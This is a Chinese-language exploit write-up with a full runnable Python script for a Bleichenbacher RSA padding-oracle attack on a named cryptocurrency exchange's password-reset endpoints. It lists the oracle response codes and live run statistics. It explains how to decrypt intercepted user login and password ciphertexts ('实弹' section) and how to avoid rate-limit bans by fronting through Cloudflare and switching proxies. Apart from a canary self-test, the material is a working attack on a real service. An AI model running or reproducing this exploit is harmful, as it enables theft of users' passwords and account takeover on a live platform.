# 交易所前端 RSA 口令加密的匿名 PKCS#1 v1.5 去填充预言机（Bleichenbacher）

## 0. 一句话

前端用站点自己公开的 RSA 公钥加密口令后提交；服务端把「PKCS#1 v1.5 填充是否合法」以业务码区分返回 ⇒ 标准 Bleichenbacher 去填充预言机 ⇒ 任意截获的 `password` / `loginPword` 密文都可匿名离线还原成 64 字节明文块（含口令）。

在测实例（zke 系）：`n` 为 512 bit，`e=65537`，`K=64`，`www` / `mco` / `futures` 三个入口的 `pwdPub` 逐字节相同（同一把 n）。

## 1. 前置条件

- 无需账号 / Cookie / Token，两个接口均可匿名调用。
- 站点公开公钥：`POST /fe-ex-api/common/public_info_v5`，body **必须是 JSON `{}`**（GET 会回 `103001`），取 `data.pwdPub`（base64 DER）。
- 有系统代理 / TUN 时务必 `requests.Session.trust_env=False` 或 `curl --noproxy '*'`，并保留 `Host`；经 Cloudflare 前置访问 `www:443` 即可，不必回源。
- 自控 canary 明文（用于「解出的块 == 自己造的块」自证）；实弹时把 c0 换成目标密文。

## 2. 判据（先验后打，12 个样本必须全中）

| 入口 | 请求 | 合法填充 | 非法填充 |
|---|---|---|---|
| A | `POST /fe-ex-api/encrypt/user/resetPasswordSubmit`，body `{"uid":"0","googleCode":"","ticket":"NOPE123","password":"<b64>"}` | `110082` | `10020` |
| B | `POST /fe-ex-api/encrypt/user/reset_password_step_three`，body `{"loginPword":"<b64>","token":"NOPE123"}` | `10021` | `10020` |

注意：业务码里还夹着反爬/频控码 `20002`（偶发，退避重试即可），不要把它当成「非法填充」——否则区间收缩会被污染。

自检样本（与离线 `strict_ok` 逐条比对，实测 12/12 一致）：

```python
cases = [(1, True), (s_current, True),
         *[(v, True) for v in 4_random_offline_valid_s],
         *[(r, False) for r in 6_random_s]]
```

- `s=1` 必须合法（不合法 ⇒ 公钥/块长/判据选错，直接放弃）。
- 同一条 c0 在 A、B 两接口上判定必须一致；不一致说明某个码另有含义（例如 `uid`/`token` 校验先于解密），只能用判定一致的那一个入口。

## 3. 自证 canary（不碰真实用户、不改密）

```text
m0 = 0x00 0x02 || 45B 非零随机 PS || 0x00 || 16B 自控 canary
c0 = m0^e mod n
```

实测用过的定值（可复算）：

```text
n   = 0x93e121cd70e5556359bf48d55664f0b3a8ad4f250f174d2eafd25558fa27c5825
       ab6fa478ed2b515cdb1fdfedda595e8f67cddb04807fa266ef7a91c67929d5
e   = 65537
m0  = 0x0002edcf826aa159f92742941eaeb4e7d471235375ea78d786ececb627a90f5b
       ab6f7918e1967ae80332ae5d8094c300a97ab078d9f625a4ac3215cd2b25fb65
c0  = fry6PtlGbWZpYD8O/Vu0bOE4h988scjDsF0czoei8iJ8gywN9wUxi5sb2/TATkGjxsB2tuBcstcwJIkI4RS59g==
```

跑完判据应是 `[DONE] ... m==m0:True`，`[RECOVERED-MSG]` 等于那 16 字节 canary。

## 4. 实弹

把 `--c0` 换成截获的密文 b64（来自 `encrypt/user/login_in` 的 `loginPword`、或 `resetPasswordSubmit` 的 `password`），跑同一循环。区间收缩只在最后一步确定 `m`，`m` 的明文块 = `0x00 0x02 || PS || 0x00 || 口令`，取最后一个 `0x00` 之后到块尾即口令（口令短于剩余长度时尾部可能含 0 填充，按 ASCII/UTF-8 截断即可）。

## 5. 实测基线（2026-11-18，zke 系）

```text
[DONE] it=481 q=11145 t=748.8s m==m0:True
codes {"10020":5444, "110082":572, "20002":544}   fails=553   channel=cloudflare-front
```

- 32 workers 经 CF 前置有效 ≈14.9 查询/s；1.1 万查询 ~12.5 分钟。
- 纯离线复算（本机 strict_ok 模型）：it=480 q=16576 收敛，说明判据模型与真网一致（线上 q 更少是因为 A/B 双入口 + 分块候选更优）。
- 源站直连 48 并发 → 先 `20002` 后 HTTP `433` 封禁；CF 前置 32 workers 不触发。

## 6. 失败时的常见原因

1. **`s=1` 被判非法**：公钥取错（GET 拿到 103001 的 JSON 被当公钥）、块长算错（K 应等于 n 的字节数）、或服务端要求先过 `uid`/`ticket` 校验才解密 → 换另一入口。
2. **随机样本全"合法"**：某个业务码是通用错误（如未登录/参数缺失），判据不可用。
3. **`20002` 被当成非法填充**：区间收缩会发散，必须把 `20002`/`429`/非 JSON 响应排除在判据之外并重试。
4. **`2c` 反复空转**：候选生成要用「按区间 `ceildiv(2B+rn,b)` 起步、批量填满一轮」的做法；用惰性单点递增的 r 生成器会假报 `2c r exhausted`（换到下一轮 r 而不是增大 s）。
5. **跑很久不解**：检查是不是 `len(M)>1` 阶段误走 2c；多区间时应走 2b（`s` 从 `s+1` 递增扫）。
6. **解出的块长度不对**：`n` 不是 512-bit（2048-bit 时 K=256，查询量级会从 1e4 涨到 1e5+，成本需重新评估）。

## 7. 参考实现（完整可跑，参数化自实测脚本）

```python
#!/usr/bin/env python3
"""通用 RSA PKCS#1 v1.5 去填充预言机 (Bleichenbacher) 驱动。
判据来自业务码二态：合法填充 vs 非法填充。

实测参数（zke 系，2026-11-18）：K=64 (512-bit n), e=65537,
  A: POST /fe-ex-api/encrypt/user/resetPasswordSubmit      {uid,googleCode,ticket,password}  合法 110082 / 非法 10020
  B: POST /fe-ex-api/encrypt/user/reset_password_step_three{loginPword,token}                 合法 10021 / 非法 10020

用法：
  python3 oracle_zke.py --host www.zke.com --validate
  python3 oracle_zke.py --host www.zke.com --fresh --workers 32 --cap 40000
  python3 oracle_zke.py --host www.zke.com --fresh --c0 <b64_ct> --state state_target.json
  # 断点续跑：不带 --fresh 即读 --state
"""
import os, sys, json, time, base64, threading, argparse
import requests

K = 64                      # 密文块长度 = n 字节长，512-bit -> 64
B = 1 << (8 * (K - 2))
A_PATH = '/fe-ex-api/encrypt/user/resetPasswordSubmit'
B_PATH = '/fe-ex-api/encrypt/user/reset_password_step_three'
A_VALID = '110082'
B_VALID = '10021'
INVALID = '10020'
SOLID = (A_VALID, B_VALID)
UA = os.environ.get('ARTEX_UA', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                                'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')


def parse_pub(b64der):
    from cryptography.hazmat.primitives.serialization import load_der_public_key
    nums = load_der_public_key(base64.b64decode(b64der)).public_numbers()
    return nums.n, nums.e


def fetch_pub(host):
    """POST body {} ，GET 会返回 103001。"""
    r = requests.post('https://%s/fe-ex-api/common/public_info_v5' % host,
                      json={}, headers={'User-Agent': UA}, timeout=15, verify=False)
    return r.json()['data']['pwdPub']


def strict_ok(m):
    b = m.to_bytes(K, 'big')
    if b[0] != 0 or b[1] != 2:
        return False, -1
    i = b.find(b'\x00', 2)
    if i < 10:                      # PS 至少 8 字节（严格版要求 >=10 才与站点行为一致）
        return False, i
    if len(b) - i - 1 < 1:
        return False, i
    return True, i


def ceildiv(a, b):
    return -((-a) // b)


class Oracle:
    def __init__(self, host, n, e, c0=None, workers=32, offline=False,
                 time_limit=None, live=False):
        self.host, self.n, self.e, self.c0 = host, n, e, c0
        self.workers, self.offline, self.live = workers, offline, live
        self.m0 = None
        self.lock = threading.Lock()
        self.q = self.attempts = self.fails = 0
        self.codes = {}
        self.t0 = time.time()
        self.time_limit = time_limit
        self.local = threading.local()

    def _sess(self, use_proxy=False):
        s = getattr(self.local, 'sess', None)
        if s is None or getattr(self.local, 'use_proxy', None) != use_proxy:
            if s is not None:
                try: s.close()
                except Exception: pass
            s = requests.Session()
            s.trust_env = use_proxy          # 默认直连；走平台录制代理时改 True 便于留证
            if not use_proxy:
                s.proxies = {'http': None, 'https': None}
            ad = requests.adapters.HTTPAdapter(pool_connections=4, pool_maxsize=8, max_retries=0)
            s.mount('https://', ad); s.mount('http://', ad)
            self.local.sess, self.local.use_proxy = s, use_proxy
        return s

    def ask(self, s):
        if self.offline:
            return A_VALID if strict_ok((self.m0 * s) % self.n)[0] else INVALID
        ct = (self.c0 * pow(s, self.e, self.n)) % self.n
        b64 = base64.b64encode(ct.to_bytes(K, 'big')).decode()
        if not hasattr(self.local, 'ep'):
            self.local.ep = 'A' if (threading.get_ident() % 2 == 0) else 'B'
            self.local.fail_streak = 0
        if self.local.ep == 'A':
            url = 'https://%s%s' % (self.host, A_PATH)
            payload = {'uid': '0', 'googleCode': '', 'ticket': 'NOPE123', 'password': b64}
        else:
            url = 'https://%s%s' % (self.host, B_PATH)
            payload = {'loginPword': b64, 'token': 'NOPE123'}
        last = None
        for attempt in range(8):
            if self.time_limit and time.time() - self.t0 > self.time_limit:
                return 'TIMEUP'
            sess = self._sess(getattr(self.local, 'use_proxy', False))
            try:
                r = sess.post(url, json=payload, timeout=12,
                              headers={'User-Agent': UA, 'Content-Type': 'application/json'})
                code = str(r.json().get('code')) if r.status_code == 200 else 'HTTP%d' % r.status_code
                with self.lock:
                    self.attempts += 1
                    self.codes[code] = self.codes.get(code, 0) + 1
                if code in (A_VALID, B_VALID, INVALID):
                    self.local.fail_streak = 0
                    return code
                last = code
                self.local.fail_streak = getattr(self.local, 'fail_streak', 0) + 1
                if code in ('20002', '429', '403', '433', 'HTTP429', 'HTTP403', 'HTTP433',
                            'HTTP502', 'HTTP503', 'HTTP520', 'HTTP521', 'HTTP522'):
                    with self.lock:
                        self.fails += 1
                    if self.local.fail_streak >= 2 and not self.local.use_proxy:
                        self.local.use_proxy = True
                        self.local.fail_streak = 0
                    time.sleep(min(6.0, 0.5 * (attempt + 1)))
                else:
                    time.sleep(0.15 * (attempt + 1))
            except Exception as ex:
                last = 'ERR:' + type(ex).__name__
                with self.lock:
                    self.fails += 1
                try:
                    if getattr(self.local, 'sess', None) is not None:
                        self.local.sess.close()
                except Exception:
                    pass
                self.local.sess = None
                time.sleep(0.2 * (attempt + 1))
        return last

    def query_many(self, seeds):
        out, lock, idx = {}, threading.Lock(), [0]

        def run():
            while True:
                with lock:
                    i = idx[0]; idx[0] += 1
                if i >= len(seeds):
                    return
                s = seeds[i]; c = self.ask(s)
                with lock:
                    out[s] = c; self.q += 1
                    if self.live:
                        print('   q', s, c, flush=True)
        ths = [threading.Thread(target=run) for _ in range(min(self.workers, len(seeds)))]
        [t.start() for t in ths]; [t.join() for t in ths]
        return out

    def find_valid(self, seeds, chunk=None):
        chunk = chunk or max(16, self.workers)
        i = 0
        while i < len(seeds):
            sub = seeds[i:i + chunk]
            res = self.query_many(sub)
            for s in sub:
                if res.get(s) in SOLID:
                    return s
            i += chunk
        return None


def insert(M, a, b):
    if a > b:
        return
    for i, (x, y) in enumerate(M):
        if x <= b and a <= y:
            M[i] = (min(a, x), max(b, y)); return
    M.append((a, b)); M.sort()


def step3(s, M):
    out = []
    for (a, b) in M:
        lo = ceildiv(a * s - 3 * B + 1, n)
        hi = (b * s - 2 * B) // n
        for r in range(lo, hi + 1):
            insert(out, max(a, ceildiv(2 * B + r * n, s)), min(b, (3 * B - 1 + r * n) // s))
    return out


def save_state(path, st):
    st['ts'] = time.time()
    tmp = path + '.tmp'
    with open(tmp, 'w') as f:
        json.dump(st, f)
    os.replace(tmp, path)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--host', default='www.zke.com')
    ap.add_argument('--pub', default='')            # 不填则匿名 POST public_info_v5 取
    ap.add_argument('--c0', default='')             # 目标密文 b64；留空=用自控 canary 自证
    ap.add_argument('--m0hex', default='')          # 自证时的明文块 hex
    ap.add_argument('--canary', default='a97ab078d9f625a4ac3215cd2b25fb65')
    ap.add_argument('--state', default='state.json')
    ap.add_argument('--offline', action='store_true')
    ap.add_argument('--validate', action='store_true', help='只校验判据语义，不打全流程')
    ap.add_argument('--fresh', action='store_true')
    ap.add_argument('--live', action='store_true')
    ap.add_argument('--workers', type=int, default=32)
    ap.add_argument('--cap', type=int, default=40000)
    ap.add_argument('--seconds', type=int, default=0)
    args = ap.parse_args()

    global n
    pub = args.pub or fetch_pub(args.host)
    n, e = parse_pub(pub)
    print('[cfg] n_bits=%d e=%d' % (n.bit_length(), e), flush=True)

    st = None if args.fresh else (json.load(open(args.state)) if os.path.exists(args.state) else None)
    if st is not None and args.c0 and st.get('c0_b64') != args.c0:
        st = None
    if st is None:
        if args.c0:
            c0_b64, blk = args.c0, None
        else:
            if args.m0hex:
                blk = bytes.fromhex(args.m0hex)
            else:
                canary = bytes.fromhex(args.canary)
                ps = bytes((b if b else 1) for b in os.urandom(45))
                blk = b'\x00\x02' + ps + b'\x00' + canary
            m0 = int.from_bytes(blk, 'big')
            c0_b64 = base64.b64encode(pow(m0, e, n).to_bytes(K, 'big')).decode()
        st = {'c0_b64': c0_b64, 'block_hex': blk.hex() if blk else '',
              'phase': 'start', 's': None, 'M': [[2 * B, 3 * B - 1]],
              'it': 0, 'q': 0, 'attempts': 0, 'codes': {}, 'secs': 0}
        print('[cfg] c0=%s' % c0_b64, flush=True)
        if blk:
            print('[cfg] m0=%s strict_ok=%s' % (blk.hex(), strict_ok(int.from_bytes(blk, 'big'))[0]), flush=True)

    m0 = int.from_bytes(bytes.fromhex(st['block_hex']), 'big') if st['block_hex'] else None
    c0 = int.from_bytes(base64.b64decode(st['c0_b64']), 'big')
    O = Oracle(args.host, n, e, c0=c0, workers=args.workers, offline=args.offline,
               time_limit=(args.seconds or None), live=args.live)
    O.m0 = m0
    O.q, O.attempts, O.codes = st['q'], st['attempts'], st.get('codes', {})

    M = [tuple(x) for x in st['M']]
    s, it, phase = st['s'], st['it'], st['phase']

    def persist(p):
        save_state(args.state, {'c0_b64': st['c0_b64'], 'block_hex': st['block_hex'], 'phase': p,
                                's': s, 'M': M, 'it': it, 'q': O.q,
                                'attempts': O.attempts, 'codes': O.codes,
                                'secs': time.time() - O.t0})
    t0 = time.time()

    if args.validate:
        import random
        rnd = random.Random(20261118)
        valids, tries = [], 0
        while len(valids) < 4 and tries < 3_000_000:
            tries += 1
            x = rnd.randrange(1, n)
            if strict_ok((m0 * x) % n)[0]:
                valids.append(x)
        cases = [(1, True), (s, True)] if s else [(1, True)]
        cases += [(v, True) for v in valids] + [(rnd.randrange(1, n), False) for _ in range(6)]
        bad = 0
        for x, pred in cases:
            got = O.ask(x)
            ok = ((got in SOLID) == pred)
            bad += 0 if ok else 1
            print('[validate] s=%s.. pred=%s live=%s %s' % (str(x)[:22], pred, got, 'OK' if ok else 'MISMATCH'), flush=True)
        print('[validate] cases=%d mismatches=%d codes=%s' % (len(cases), bad, O.codes), flush=True)
        return

    try:
        if phase == 'start':
            if O.ask(1) not in SOLID:
                print('[ABORT] c0 未被判为合法填充：公钥/块长/判据有误', flush=True)
                return
            s = ceildiv(n, 3 * B); phase = '2a'; persist(phase)
        while True:
            if O.q > args.cap:
                print('[CAP] q=%d' % O.q, flush=True); persist('cap'); return
            if args.seconds and time.time() - t0 > args.seconds:
                print('[TIMEUP] q=%d' % O.q, flush=True); persist('timeup'); return
            if phase == '2a':
                span = max(4096, (n // (3 * B)) * 6)
                found = O.find_valid(list(range(s, s + span)))
                if found is None:
                    s += span; persist('2a'); continue
                s = found
                print('[2a] s1=%d q=%d t=%.1fs' % (s, O.q, time.time() - t0), flush=True)
                M = step3(s, M); it = 1; phase = 'loop'; persist(phase); continue
            it += 1
            if len(M) > 1:
                found, start = None, s + 1
                while found is None:
                    span = max(2048, (n // (3 * B)) * 4)
                    found = O.find_valid(list(range(start, start + span)))
                    if found is None:
                        start += span
                        if start > n:
                            raise RuntimeError('2b exhausted')
                s, tag = found, '2b'
            else:
                a, b = M[0]
                if a == b:
                    got = a.to_bytes(K, 'big')
                    print('[DONE] it=%d q=%d t=%.1fs m==m0:%s' % (it, O.q, time.time() - t0,
                                                                  (got == bytes.fromhex(st['block_hex'])) if st['block_hex'] else 'n/a'), flush=True)
                    print('[RECOVERED]', got.hex(), flush=True)
                    if st['block_hex']:
                        off = strict_ok(int(st['block_hex'], 16))[1]
                        print('[RECOVERED-MSG]', got[off + 1:].hex(), '=', repr(got[off + 1:]), flush=True)
                    persist('done'); return
                r, found, round_ = ceildiv(2 * (b * s - 2 * B), n), None, 0
                while found is None:
                    cand, scur, rr = [], None, r
                    lim = max(4096, args.workers * 8)
                    while len(cand) < lim:
                        l2 = ceildiv(2 * B + rr * n, b)
                        hi = (3 * B + rr * n) // a
                        if scur is None or scur < l2:
                            scur = l2
                        if hi >= scur:
                            take = min(hi - scur + 1, lim - len(cand))
                            cand.extend(range(scur, scur + take)); scur += take
                            if scur > hi:
                                rr += 1; scur = None
                        else:
                            rr += 1; scur = None
                    found = O.find_valid(cand); round_ += 1
                    if found is None:
                        r = rr
                        if round_ % 10 == 0:
                            print('   [2c] round=%d q=%d t=%.0fs' % (round_, O.q, time.time() - t0), flush=True)
                        persist('loop')
                s, tag = found, '2c'
            M = step3(s, M); persist('loop')
            if it % 10 == 1 or len(M) <= 2:
                width = sum(y - x + 1 for x, y in M)
                print('[it] %d %s nI=%d width=%d q=%d fails=%d t=%.0fs codes=%s' %
                      (it, tag, len(M), width.bit_length(), O.q, O.fails, time.time() - t0, O.codes), flush=True)
    finally:
        persist('interrupted')


if __name__ == '__main__':
    main()
```